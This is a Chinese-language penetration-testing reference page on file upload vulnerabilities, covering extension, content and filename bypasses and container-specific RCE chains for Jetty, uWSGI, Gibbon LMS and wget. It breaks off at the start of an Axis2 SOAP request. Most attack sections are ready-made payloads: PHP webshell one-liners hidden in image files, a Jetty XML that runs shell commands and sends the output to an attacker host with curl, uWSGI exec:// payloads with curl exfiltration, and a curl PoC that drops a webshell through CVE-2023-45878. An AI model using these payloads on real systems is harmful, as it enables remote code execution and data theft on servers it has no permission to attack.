---
attack_surface: [协议解析差异, 编码/序列化滥用, 配置缺陷]
impact: [远程代码执行, 权限提升, 信息泄露, 完整性破坏]
risk_level: 高
---

# File Upload — 文件上传漏洞（绕过、解析特性与利用链）

> 关联文档：[Tomcat](../../Web%20Servers%20&%20Middleware/Tomcat/README.md) · [WAF Bypass](WAF%20Bypass.md) · [File Inclusion/Path Traversal](../../User%20input/Reflected%20Values/File%20Inclusion-Path%20Traversal/README.md) · [SSRF](../../User%20input/Reflected%20Values/SSRF/README.md) · [Java Deserialization](../../User%20input/Structured%20objects/Deserialization/README.md)

---

# 0x01 原理与分类

## 1.0 TL;DR

文件上传漏洞是应用把攻击者可控的文件名、内容与落盘路径当成可信输入，导致文件被写进 Web 可访问或可执行目录。攻击链是「定位上传点 → 绕过扩展名/内容/路径校验 → 把可执行文件落到可解析位置 → 访问触发」，不能直接执行时也会被用作任意文件写、任意文件读以及 XSS/XXE/SSRF 的跳板。本文名词：多后缀解析是 Apache 下只要文件名含 `.php` 就按 PHP 处理的特性；NTFS ADS 是用备用数据流生成「受禁后缀空文件」的技巧；junction（目录联接）是指向 webroot 的重解析点；polyglot 是同时满足多种格式的文件；ZIP 的 EOCD 是中央目录结束记录，不同解析器可能锚定不同的 EOCD。

## 1.1 攻击面

| 攻击面 | 入口与载体 | 校验盲区 | 直接后果 |
|---|---|---|---|
| 文件名 | 上传表单的 `filename`、保存路径参数 | 大小写、双/多后缀、特殊字符、空字节、末尾点、保留名、长度截断 | 写入可执行后缀、逃逸上传目录 |
| 文件内容 | 文件头/幻数、Content-Type、元数据、图片块 | 仅看头部魔数、信任客户端 MIME、二次渲染未清理块数据 | 图片马、polyglot、库层命令执行 |
| 存储路径 | `path`/`jobDirectory`/`token` 等参数、按用户子目录 | 未规范化、未限制在基目录内 | 任意文件写、目录穿越 |
| 服务端处理链 | 自动解压、图片重编码、热部署、中间件解析 | 验证路径与提取/执行路径不一致 | 解压穿越、自动部署 RCE、解析漏洞 |
| 下游链式利用 | 上传文件被浏览器/解析器/服务器消费 | 类型嗅探差异、XML/SVG/PDF 解析 | 存储型 XSS、XXE、SSRF、任意文件读取 |

## 1.2 分类依据

按「校验在何处被绕过」与「目标组件/格式」两条轴划分：

- **通用绕过**：针对扩展名检查、内容检查、重命名/竞争/文件名技巧与特定语言（PHP/ASP）配置文件的绕过，不依赖某个具体产品。
- **容器/服务/框架特定技巧**：Jetty、uWSGI、Gibbon LMS、wget、Axis2 SOAP、UniSharp Laravel Filemanager、GZIP 请求体处理，利用组件自身的部署或解析特性。
- **操作系统特性**：Windows NTFS 的 ADS 与 junction 改变了「文件名」和「落盘位置」的语义。
- **文件格式特定技巧**：ZIP/TAR 自动解压、ZIP 名走私、拼接 ZIP、polyglot、JSON 伪装 PDF，利用格式结构与解析器差异。
- **处理库漏洞**：ImageMagick（ImageTragick）与 PHP-GD 在解析/重编码图片时执行或保留攻击者数据。
- **中间件解析特性**：Apache/Nginx/IIS 对后缀、路径信息与分号的解析差异。
- **从上传到其他漏洞**：把上传能力当作原语，链到 XSS、XXE、SSRF、SQLi、命令注入、任意文件读写等。

---

# 0x02 检测 / 前置条件

## 2.1 侦察与指纹

### 2.1.1 上传点与校验类型

先枚举所有接收文件的功能点：头像/附件、导入、富文本图片、表单附件、备份恢复、头像裁剪等。对每个点分别测试三类校验：

- **扩展名**：改大小写、加双后缀、末尾加点、插特殊字符或空字节，观察是否被重命名/拒绝。
- **内容**：改 `Content-Type`、加图片魔数、在元数据或文件尾部追加代码，观察是否仍被接受。
- **路径**：改文件名或路径参数为 `../`、绝对路径、点文件名，观察保存位置与回显。

### 2.1.2 组件与中间件指纹

| 指纹对象 | 探测方法 | 能确认什么 |
|---|---|---|
| Apache 换行解析 | 上传 `1.php\x0A` 后访问 `/1.php%0a` | 是否存在 CVE-2017-15715 类解析（见 8.1） |
| PHP-FPM 路径信息 | 访问 `/uploadfiles/x.png/.php`，结合 `cgi.fix_pathinfo`/`security.limit_extensions` | 是否存在 Nginx + PHP-FPM 解析漏洞（见 8.2） |
| IIS | 版本、`.asp`/`.asa` 目录行为、分号后缀 | IIS 6.0/7.5 解析特性（见 8.3） |
| Jetty | `$JETTY_BASE/webapps/` 是否可写、是否热部署 | 上传 `*.xml`/`*.war` 能否触发执行（见 4.1） |
| uWSGI | 是否存在可替换的 `uwsgi.ini`、是否自动重载 | 配置解析期命令执行（见 4.2） |
| 服务端处理 | 上传后文件被自动解压、被图片库重编码 | 解压穿越/图片马是否可行（见 0x06） |

`Content-Type` 与 multipart 层面的 WAF 差异（`\n` 与 `\r\n`）见 [WAF Bypass](WAF%20Bypass.md)。

### 2.1.3 回显与副作用观察

重点观察上传后的保存路径、重命名规则、响应状态与报错、是否二次渲染、是否解压、是否生成缩略图。这些信息决定后续走「直接执行后缀」还是「图片马/解压穿越/路径穿越」路线。

## 2.2 前置条件与限制

| 场景 | 前置条件 | 限制与边界 |
|---|---|---|
| 直接执行 webshell | 上传目录在 Web 解析路径内且脚本可执行 | 需目标解析对应后缀；白名单严格时需配合解析特性或配置文件 |
| 路径穿越落盘 | 保存路径由用户参数拼接且未规范化 | 受目标目录权限、Web 服务器账户写权限限制 |
| 图片马 | 服务端接受图片且会按原扩展名解析 | 若服务端二次渲染并重写像素，需用 PLTE/IDAT/tEXt 等块技术 |
| 自动解压 | 服务端对上传归档自动解压 | 需条目名可穿越或被符号链接跟随；解压前校验条目名可阻断 |
| 中间件解析 | 目标存在特定版本/配置（Apache 2.4.0–2.4.29、PHP-FPM、IIS 6.0/7.5） | 配置修复后失效；需以 `%0a`、`/.php`、分号等实测确认 |
| 组件热部署 | Jetty 可写 `webapps` 且热部署开启；uWSGI 配置可替换并重载 | 未开启热部署/未重载则不触发 |

---

# 0x03 通用绕过技术

## 3.1 扩展名检查绕过

### 3.1.1 机制

应用常用黑名单或白名单校验扩展名，但不同语言/后端对「什么后缀可被解析」的认定很宽，且文件名在到达文件系统前会经过多层规范化。可利用的差异包括：大小写、允许后缀前置/后置、双后缀与多后缀、特殊 ASCII/Unicode 字符、空字节截断、NTFS 备用数据流（ADS）、以及文件名长度截断。

可能被解析的文件后缀：

- **PHP**: `.php`, `.php2`, `.php3`, `.php4`, `.php5`, `.php6`, `.php7`, `.phps`, `.phps`, `.pht`, `.phtm`, `.phtml`, `.pgif`, `.shtml`, `.htaccess`, `.phar`, `.inc`, `.hphp`, `.ctp`, `.module`

- **Working in PHPv8**: `.php`, `.php4`, `.php5,` `.phtml`, `.module`, `.inc`, `.hphp`, `.ctp`

- **ASP**: .asp, `.aspx`, `.config`, `.ashx`, `.asmx`, `.aspq`, `.axd`, `.cshtm`, `.cshtml`, `.rem`, `.soap`, `.vbhtm`, `.vbhtml`, `.asa`, `.cer`, `.shtml`

- **Jsp**: `.jsp`, `.jspx`, `.jsw`, `.jsv`, `.jspf`, `.wss`, `.do`, `.action`

- **Coldfusion**: `.cfm`, `.cfml`, `.cfc`, `.dbm`

- **Flash**: `.swf`

- **Perl**: `.pl`, `.cgi`

- **Erlang Yaws Web Server**: `.yaws`

### 3.1.2 怎么用（payload 原样）

1. 测试上面列出的文件后缀，并且对文件后缀进行大小写修改

2. 在可执行文件后缀之前添加允许的文件后缀：

   - `file.png.php`
   - `file.png. Php5`

3. 在文件后缀结尾添加特殊的 **`ascii`** 字符或者 **`Unicode`** 字符：

   - `file.php%20`
   - `file.php%0a`
   - `file.php%00`
   - `file.php%0d%0a`
   - `file.php/`
   - `file.php.\\`
   - `file.`
   - `file.php….`
   - `file.pHp5….`

4. 使用双后缀或多后缀或在后缀之间或结尾填充垃圾数据

   - `file.png.php`
   - `file.png.pHp5`
   - `file.php%00.png`
   - `file.php%00.png%00`
   - `file.php\\x00.png`
   - `file.php\\x00.png\\x00`
   - `file.php%0a.png`
   - `file.php%0d%0a.png`
   - `flile.phpJunk123png`
   - `file.png.jpg.php`
   - `file.php%00.png%00.jpg`

5. 在可执行文件后缀之后添加允许的文件后缀或错误的文件后缀（如：**apache httpd 多后缀解析**，只要文件中含有 **`.php`** ,但不要求以 **`.php`** 结尾,该类文件均可被视为 `php` 文件执行）

   - `file.php.png`
   - `file.php.sing3r`

6. 在 Windows 环境下，尝试使用 NTFS 备用数据流（ADS）。对于通过 ADS 生成的 **_由禁止后缀结尾的空文件_**，寻找其他功能点或漏洞修改其文件内容后，即可获取 SHELL 。
   **NTFS ADS 特性**

   | 上传文件名                    | 服务器生成文件名  | 实际文件内容 |
   | ----------------------------- | ----------------- | ------------ |
   | `Test.php:a.jpg`              | `Test.php`        | 空           |
   | `Test.php::$DATA`             | `test.php`        | 实际内容     |
   | `Test.php::$INDEX_ALLOCATION` | `test.php` 文件夹 | /            |
   | `Test.php::$DATA.jpg`         | `0.jpg`           | 实际内容     |
   | `Test.php::$DATA\\aaa.jpg`    | `aaa.jpg`         | 实际内容     |

7. 利用操作系统的限制或者应用程序的错误，触发文件保存中文件名的长度限制，切断允许后缀字符。

```shell
# Linux maximum 255 bytes
/usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l 255
Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9Ae0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8Af9Ag0Ag1Ag2Ag3Ag4Ag5Ag6Ag7Ag8Ag9Ah0Ah1Ah2Ah3Ah4Ah5Ah6Ah7Ah8Ah9Ai0Ai1Ai2Ai3Ai4 # minus 4 here and adding .png

# Upload the file and check response how many characters it alllows. Let's say 236
python -c 'print "A" * 232'
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
# Make the payload
AAA<--SNIP 232 A-->AAA.php.png
```

> 原文的 `python -c 'print "A" * 232'` 为 Python 2 语法；在现代环境可写成 `python3 -c 'print("A" * 232)'`，其余 payload 不变。

### 3.1.3 条件与失败场景

- 白名单比黑名单更难绕过：未知后缀直接拒绝时，需转向多后缀解析、配置文件（`.htaccess`/`.user.ini`）或中间件特性。
- 空字节截断依赖旧运行时；现代 PHP 与多数框架会拒绝或剥离开头的 `%00`。
- 大小写是否生效取决于文件系统与后端匹配方式（Windows 不区分大小写、Linux 区分）。
- NTFS ADS 仅在 Windows/NTFS 生效；`::$DATA`、`::$INDEX_ALLOCATION` 的行为随保存实现变化。
- 长度截断受 OS 文件名上限（Linux 255 字节）与组件自身截断（如 wget 的 236）共同影响。

## 3.2 内容检查绕过

### 3.2.1 机制

服务端常通过 `Content-Type`、文件头魔数、图片元数据或图片解码结果判断类型。可以分别从「声明类型」「头部字节」「可附加数据」「重编码后仍保留的块」四个层面伪造。

### 3.2.2 怎么用（payload 原样）

- **Content-Type**：尝试修改 `Content-Type` 头为 `image/png` , `text/plain` , `application/octet-stream` 等，以绕过检测。

  - Content-Type 头字典：[SecLists content-type 字典](https://github.com/danielmiessler/SecLists/blob/master/Discovery/Web-Content/web-all-content-types.txt)

- **幻数**：Magic Number（幻数）是在计算机科学中常用的一个概念，它通常是一个固定长度的字节序列，用于标识文件格式、数据流或协议等的特定属性。这些字节序列通常出现在文件的开头，被称为文件头，也有可能出现在文件的其他位置。通过在文件开头添加真实图像的字节可绕过幻数检查。Magic Number List：[Wikipedia List of file signatures](https://en.wikipedia.org/wiki/List_of_file_signatures)

  - 在元数据里面插入代码：`exiftool -Comment="<?php echo 'Command:'; if($_POST){system($_POST['cmd']);} __halt_compiler();" img.jpg`
  - 在图片结尾追加代码：`echo '<?php system($_REQUEST['cmd']); ?>' >> img.png`

- **文件压缩**：对于文件压缩，如 PHP 中的 PHP-GD 库，可以使用 PLTE 块技术：[Synacktiv PNG 持久化 payload](https://www.synacktiv.com/publications/persistent-php-payloads-in-pngs-how-to-inject-php-code-in-an-image-and-keep-it-there.html) 插入一些经过压缩后仍然存在的文本，从而插入恶意代码。

  - Github with the code：[astrolock gen_plte_png.php](https://github.com/synacktiv/astrolock/blob/main/payloads/generators/gen_plte_png.php)

- **文件 size 重置**：对于文件大小重置，如 PHP-GD 库的 `imagecopyresized` 或 `imagecopyresampled` 函数，可以使用 IDAT 块技术：[Synacktiv PNG 持久化 payload](https://www.synacktiv.com/publications/persistent-php-payloads-in-pngs-how-to-inject-php-code-in-an-image-and-keep-it-there.html) 插入一些经过压缩后仍然存在的文本，从而插入恶意代码。使用 `thumbnailImage` 函数则可以 tEXt 块技术：[Synacktiv PNG 持久化 payload](https://www.synacktiv.com/publications/persistent-php-payloads-in-pngs-how-to-inject-php-code-in-an-image-and-keep-it-there.html)。

  - IDAT 块技术 Github with the code：[astrolock gen_idat_png.php](https://github.com/synacktiv/astrolock/blob/main/payloads/generators/gen_idat_png.php)

  - tEXt 块技术 Github with the code：[astrolock gen_tEXt_png.php](https://github.com/synacktiv/astrolock/blob/main/payloads/generators/gen_tEXt_png.php)

### 3.2.3 条件与失败场景

- 仅信任 `Content-Type` 的实现可直接改头绕过；若服务端做魔数校验，需在文件头补真实字节。
- 幻数检查若限定「开头固定偏移」，把代码放在头部之后或元数据中即可；若做完整格式校验则可能失败。
- 图片重编码（resize/thumbnail）会重写像素：普通尾部追加的代码会丢失，需要用 PLTE/IDAT/tEXt 等重编码后仍保留的块。
- 若服务端用同一套严格解析器同时做校验与保存，内容层绕过可能被彻底堵死。

## 3.3 其他绕过

### 3.3.1 机制

除扩展名与内容外，还可利用重命名功能、文件包含、条件竞争、同名/点文件名、非法字符、Windows 保留名、隐藏参数等应用或系统层面的缺陷。

### 3.3.2 怎么用（payload 原样）

- 查找重命名功能模块或其他安全漏洞，重命名已上传文件后缀。
- 查找本地文件包含漏洞以执行 webshell（见 [File Inclusion/Path Traversal](../../User%20input/Reflected%20Values/File%20Inclusion-Path%20Traversal/README.md)）
- 触发信息泄露
  - 多次同时上传具有相同名称的同一文件。该方法同时也适用于**“文件上传之条件竞争攻击”**，**条件竞争漏洞（Race condition）**官方概念是“发生在多个线程同时访问同一个共享代码、变量、文件等没有进行锁操作或者同步操作的场景中。upload-labs 中的 Pass-17 是一个典型的条件竞争上传代码执行逻辑：先移动，后检测，不符合再删除，符合则改名字。因此我们可以让 BurpSuite 一直发包，让 php 程序一直处于移动 php 文件到 upload 目录。这个阶段我们使用多线程并发访问上传的文件，总会有一次在上传文件到删除文件这个时间段访问到上传的 php 文件，一旦我们成功访问到上传的 php 文件，那么它就会向服务器写一个 shell。
  - 上传与已存在得文件或文件夹相同名称的文件
  - 以 `.` 、`..` 、`...` 作文上传文件的文件名。例如，在 Windows 的 Apache 中，如果应用程序将上传的文件保存在 `/www/uploads/` 目录中，以 `.` 作为文件名时，应用程序将在 `/www/` 目录中创建一个名为 “uploads” 的文件。关于 `..`，我们可以引申出一种关于绕过安全上传目录的方法。有时候上传可执行文件之后，会发现无法执行脚本代码，如果文件以原始文件名保存到服务器中，则可以尝试如 `../../../../../shell.jspx` 命名方式绕过上传安全目录，从而执行 webshell 。
  - 上传难以删除的文件，例如在 NTFS 中的 `...:.jpg`
  - 上传包含非法字符的文件，例如 windows 的文件名的非法字符 `|<>*?”`
  - 使用保留名称，例如在 Windows 中上传文件： `CON`、`PRN`、`AUX`、`NUL`、`COM1`、`COM2`、`COM3`、`COM4`、`COM5`、`COM6`、`COM7`、`COM8`、`COM9`、`LPT1`、`LPT2`、`LPT3`、`LPT4`、`LPT5`、`LPT6` 、`LPT7`、`LPT8` 和 `LPT9`。
- 上传可执行文件 `.exe` 或 `.html`，这些文件或者会被好奇之人打开（ 想多了 ）。
- 有时候上传接口可能存在控制上传文件后缀的隐藏参数或者控制上传文件保存路径的隐藏参数，可以尝试 FUZZ 参数。

### 3.3.3 条件与失败场景

- 条件竞争的成功依赖「先移动后检测」的具体实现与并发窗口，检测/删除越快窗口越小。
- `.`/`..` 文件名的效果取决于 OS 与 Web 服务器；Windows 下目录名冲突会导致错误。
- 保留名（CON/PRN/AUX/NUL/COM/LPT）只在 Windows 生效。
- `../../../../../shell.jspx` 类文件名要求保存实现直接拼接原始文件名，且目标目录可解析脚本。
- 隐藏参数需要通过参数 fuzz（如 Burp Intruder）才能发现。

## 3.4 针对特定语言的绕过

### 3.4.1 机制

除直接上传脚本后缀外，PHP 可利用 `.htaccess`、`.user.ini`、`.phar`、`.inc` 改变解析行为或参与自动加载；ASP 可利用 `.config` 执行配置。

### 3.4.2 怎么用（payload 原样）

- PHP：
  - 上传 `.htaccess`，详见相关技巧：[HackTricks PHP tricks（.htaccess）](https://hacktricks.wiki/en/network-services-pentesting/pentesting-web/php-tricks-esp/index.html#rce-via-htaccess)
  - 上传 `.user.ini`，详见相关技巧：[知乎 .user.ini 技巧](https://zhuanlan.zhihu.com/p/474484548)
  - 上传 `.phar`，通过 PHP 执行，或者包含在 PHP 脚本中；配合反序列化时见 [Java Deserialization](../../User%20input/Structured%20objects/Deserialization/README.md) 一类的对象注入链
  - 上传 `.inc`，`.inc` 文件在 PHP 中通常用来导入 PHP 文件，关于 `.inc` 文件，可能出现两种利用情况：
    - 被视为执行文件：`.inc` 文件有时候会被视为可执行文件，所以可以直接上传该文件并访问。
    - 文件包含：有时候应用程序会包含 `.inc` 文件,上传同名的 `.inc` 文件以覆盖原来的 `.inc` 文件,即可进行 GET SHELL。其次，有时候应用程序会使用 `spl_autoload_register()` 注册自动加载函数。当不提供任何参数时，PHP 会默认使用 `spl_autoload()` 函数作为自动加载函数。此时若能否上传一个包含恶意代码的 `sing3r.inc` 文件到调用 `spl_autoload_register()` 函数的 PHP 脚本所在目录中，通过反序列化调用 `sing3r` 函数，即可触发 `spl_autoload()` 自动包含 `sing3r.inc`，从而 GET SHELL。关于 `spl_autoload_register()`的利用详见本文：[FreeBuf spl_autoload_register 利用](https://www.freebuf.com/articles/network/160343.html)。
- ASP：上传 `.config`，详见相关技巧：[HackTricks IIS .config 执行](https://hacktricks.wiki/network-services-pentesting/pentesting-web/iis-internet-information-services.html#execute-config-files)

### 3.4.3 条件与失败场景

- `.htaccess` 仅在 Apache 且 `AllowOverride` 允许时生效；Nginx 不读取。
- `.user.ini` 依赖 PHP-FPM 的 `user_ini.filename` 配置，通常有生效延迟。
- `.inc` 是否可执行取决于服务器对 `.inc` 的映射；覆盖同名文件需目标可写。
- ASP `.config` 需要 IIS 对应处理程序，且上传目录需可执行。

---

# 0x04 容器 / 服务 / 框架特定技巧

## 4.1 Jetty RCE

### 4.1.1 机制

Jetty 的热部署（hot deploy）默认开启，会自动处理 `webapps` 下新增的 `*.xml` 与 `*.war` 文件。因此当服务器允许上传或写入一个 `*.xml` 到 `$JETTY_BASE/webapps/` 时，会获得一个 RCE。`$JETTY_BASE` 通常是 `/`。

### 4.1.2 怎么用（payload 原样）

1. 构造恶意 `RCE.xml`，用 Jetty `Configure` 调用 `Runtime.exec` 执行命令并把结果回连：

```xml
<?xml version="1.0"?>
<!DOCTYPE Configure PUBLIC "-//Jetty//Configure//EN" "https://www.eclipse.org/jetty/configure_10_0.dtd">
<Configure class="org.eclipse.jetty.server.handler.ContextHandler">
  <Call class="java.lang.Runtime" name="getRuntime">
    <Call name="exec">
      <Arg>
        <Array type="String">
          <Item>/bin/sh</Item>
          <Item>-c</Item>
          <Item>curl -F "r=`id`" http://PTSWARM.local:1337/</Item>
        </Array>
      </Arg>
    </Call>
  </Call>
</Configure>
```

2. 在攻击机监听回调端口：

```text
n1@hackMachine:~$ nc -nlvp 1337
Listening on 0.0.0.0 1337
Connection received on <attacker-ip> 36052
POST / HTTP/1.1
Host: PTSWARM.local:1337
User-Agent: curl/7.93.0
Accept: */*
Content-Length: 186
Content-Type: multipart/form-data; boundary=------------------------b45660e716f92773

--------------------------b45660e716f92773
Content-Disposition: form-data; name="r"

uid=1002(jetty) gid=1002(jetty) groups=1002(jetty)
--------------------------b45660e716f92773--
```

3. 将 `RCE.xml` 写入 `$JETTY_BASE/webapps/`，热部署解析后即执行命令并回连。

### 4.1.3 条件与失败场景

- 需要能写 `$JETTY_BASE/webapps/`；只读或不可写该目录时不成立。
- 热部署被关闭时，新增的 `*.xml` 不会自动处理，需等待重启或管理员操作。
- XML 需符合 Jetty `Configure` 的 DTD 与类名；版本差异可能导致 `<Configure>` 类或元素不可用。
- 命令以 Jetty 进程用户身份执行（如 `uid=1002(jetty)`），权限受该用户限制。

## 4.2 uWSGI RCE

### 4.2.1 机制

如果可以替换 uWSGI 服务器的 `.ini` 配置文件，将会获得一个 RCE。uWSGI 的配置支持 `@(...)` 指令从符号、二进制附加数据、HTTP、文件描述符、进程输出、函数调用等来源取值，配置被解析时有效负载即被执行。

### 4.2.2 怎么用（payload 原样）

恶意 `uwsgi.ini` 示例：

```ini
[uwsgi]
; read from a symbol
foo = @(sym://uwsgi_funny_function)
; read from binary appended data
bar = @(data://[REDACTED])
; read from http
test = @(http://[REDACTED])
; read from a file descriptor
content = @(fd://[REDACTED])
; read from a process stdout
body = @(exec://whoami)
; curl to exfil via collaborator
extra = @(exec://curl http://collaborator-unique-host.oastify.com)
; call a function returning a char *
characters = @(call://uwsgi_func)
```

当配置文件将被解析时，有效负载将被执行。请注意，对于要解析的配置，需要重新启动进程（通过 `Crash/DoS` 使服务重启？）或自动重新加载文件（可能正在使用的选项指示：“如果发现更改，重新加载文件”）。

重要说明： `uWSGI` 对于配置文件的解析是宽松的。先前的有效负载可以嵌入到二进制文件中（例如图像、`pdf`、`…`）。

### 4.2.3 条件与失败场景

- 必须能替换或写入被 uWSGI 读取的配置文件。
- 配置改动需要进程重启或开启自动重载才会被解析；否则不会触发。
- 解析宽松意味着恶意内容可藏在二进制文件中，但也可能被文件完整性校验发现。

## 4.3 Gibbon LMS arbitrary file write to pre-auth RCE (CVE-2023-45878)

### 4.3.1 机制

Gibbon LMS 中的一个未认证端点允许在 web root 内进行 arbitrary file write，从而通过写入 PHP 文件实现 pre-auth RCE。易受影响的版本：最高到并包括 `25.0.01`。

- Endpoint: `/Gibbon-LMS/modules/Rubrics/rubrics_visualise_saveAjax.php`
- Method: `POST`
- Required params:
  - `img`: 一个类似 data-URI 的字符串：`[mime];[name],[base64]`（服务器会忽略 `type/name`，只对尾部进行 base64 解码）
  - `path`: 目标文件名，相对于 Gibbon 安装目录（例如，`poc.php` 或 `0xdf.php`）
  - `gibbonPersonID`: 接受任意非空值（例如，`0000000001`）

### 4.3.2 怎么用（payload 原样）

Minimal PoC to write and read back a file:

```bash
# Prepare test payload
printf '0xdf was here!' | base64
# => MHhkZiB3YXMgaGVyZSEK

# Write poc.php via unauth POST
curl http://target/Gibbon-LMS/modules/Rubrics/rubrics_visualise_saveAjax.php \
-d 'img=image/png;test,MHhkZiB3YXMgaGVyZSEK&path=poc.php&gibbonPersonID=0000000001'

# Verify write
curl http://target/Gibbon-LMS/poc.php
```

上传一个最小的 webshell 并执行命令：

```bash
# '<?php system($_GET["cmd"]); ?>' base64
# PD9waHAgIHN5c3RlbSgkX0dFVFsiY21kIl0pOyA/Pg==

curl http://target/Gibbon-LMS/modules/Rubrics/rubrics_visualise_saveAjax.php \
-d 'img=image/png;foo,PD9waHAgIHN5c3RlbSgkX0dFVFsiY21kIl0pOyA/Pg==&path=shell.php&gibbonPersonID=0000000001'

curl 'http://target/Gibbon-LMS/shell.php?cmd=whoami'
```

注意：

- 该处理程序在按照 `;` 和 `,` 切分后执行 `base64_decode($_POST["img"])`，然后将字节写入 `$absolutePath . '/' . $_POST['path']`，而不验证扩展名/类型。
- 生成的代码以 web 服务用户身份运行（例如 XAMPP Apache on Windows）。

关于该漏洞的参考包括 usd HeroLab advisory 和 NVD 条目，见「参考资料」。

### 4.3.3 条件与失败场景

- 端点需可达，且 `path` 相对 Gibbon 安装目录写入；目标目录需可写、可被 Web 解析。
- 运行身份为 Web 服务用户，权限受该账户限制。
- 修复版本之后端点会校验扩展名/类型；需确认版本 ≤ `25.0.01`。
- 若 Web 目录禁止脚本执行，则只能得到文件写，无法直接 RCE。

## 4.4 wget File Upload/SSRF Trick

### 4.4.1 机制

服务器使用 `wget` 下载用户指定 URL 时，可能检查下载文件扩展名是否在白名单内。Linux 文件名最大长度为 255，但 `wget` 会把文件名截断到 236 个字符：下载名为 `"A" * 232 + ".php" + ".gif"` 的文件可绕过检查（`.gif` 是有效扩展名），而 `wget` 会把它重命名为 `"A" * 232 + ".php"`。此外可通过 302 重定向把下载名改成新名称。

### 4.4.2 怎么用（payload 原样）

```shell
#Create file and HTTP server
echo "SOMETHING" > $(python -c 'print("A"*(236-4)+".php"+".gif")')
python3 -m http.server 9080
```

```shell
#Download the file
wget 127.0.0.1:9080/$(python -c 'print("A"*(236-4)+".php"+".gif")')
The name is too long, 240 chars total.
Trying to shorten...
New name is AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA.php.
--2020-06-13 03:14:06--  http://127.0.0.1:9080/AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA.php.gif
Connecting to 127.0.0.1:9080... connected.
HTTP request sent, awaiting response... 200 OK
Length: 10 [image/gif]
Saving to: ‘AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA.php’

AAAAAAAAAAAAAAAAAAAAAAAAAAAAA 100%[===============================================>]      10  --.-KB/s    in 0s

2020-06-13 03:14:06 (1.96 MB/s) - ‘AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA.php’ saved [10/10]
```

或者可以尝试通过 302 重定到另一个文件来绕过后缀名检查，然后 `wget` 将下载具有新名称的文件。例如

```shell
$ wget https://example.com/file.zip
--2022-04-04 10:00:00--  https://example.com/file.zip
Resolving example.com (example.com)... 192.0.2.1
Connecting to example.com (example.com)|192.0.2.1|:443... connected.
HTTP request sent, awaiting response... 302 Found
Location: https://example.com/new-location/shell.jspx [following]
--2022-04-04 10:00:01--  https://example.com/new-location/shell.jspx
Resolving example.com (example.com)... 192.0.2.1
Connecting to example.com (example.com)|192.0.2.1|:443... connected.
HTTP request sent, awaiting response... 200 OK
Length: 12345 (12K) [application/jspx]
Saving to: 'shell.jspx'

shell.jspx               100%[===================>]  12.05K  --.-KB/s    in 0s

2022-04-04 10:00:01 (223 MB/s) - 'shell.jspx' saved [12345/12345]
```

请注意，假若 `wget` 与 `--trust-server-names` 参数一起使用时，上述技巧将不再有效，因为 `wget` 将会自动跟随重定向，并将重定向后的文件保存为原始文件的名称, 例如：

```shell
wget --trust-server-names https://example.com/file.zip
......
HTTP request sent, awaiting response... 302 Found
Location: https://example.com/new-location/shell.jspx
......
2022-04-04 10:00:01 (223 MB/s) - 'file.zip' saved [12345/12345]
```

### 4.4.3 条件与失败场景

- `--trust-server-names` 下 `wget` 会跟随重定向、但把文件保存为**原始 URL 的文件名**（上例仍为 `file.zip`），因此无法借重定向改后缀，302 改名技巧失效。
- 截断长度由 `wget` 版本决定；不同版本对文件名缩短的处理可能不同。
- 需要服务器确实以 `wget` 下载且只按扩展名白名单检查内容来源。

## 4.5 Axis2 SOAP uploadFile traversal to Tomcat webroot (JSP drop)

### 4.5.1 机制

基于 Axis2 的 upload 服务有时会暴露一个 `uploadFile` SOAP action，接受三个由攻击者控制的字段：`jobDirectory`（目标目录）、`archiveName`（文件名）和 `dataHandler`（base64 文件内容）。如果 `jobDirectory` 未被规范化，就会通过路径遍历获得任意文件写入，并能将 JSP 放入 Tomcat 的 webapps。默认凭据常为 `admin` / `trubiquity`。

### 4.5.2 怎么用（payload 原样）

Minimal request outline (default creds often work: `admin` / `trubiquity`):

```http
POST /services/WsPortalV6UpDwAxis2Impl HTTP/1.1
Host: 127.0.0.1
Content-Type: text/xml

